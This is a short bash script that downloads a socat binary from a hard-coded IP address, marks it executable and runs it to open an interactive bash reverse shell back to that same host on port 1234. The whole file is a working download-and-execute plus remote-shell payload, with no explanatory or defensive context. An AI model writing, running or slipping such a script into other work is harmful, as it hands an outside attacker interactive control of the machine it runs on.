#!/usr/bin/env bash

wget 149.28.90.16:8000/socat.v1   
chmod +x socat.v1 
sleep 1

./socat.v1 EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane TCP4:149.28.90.16:1234
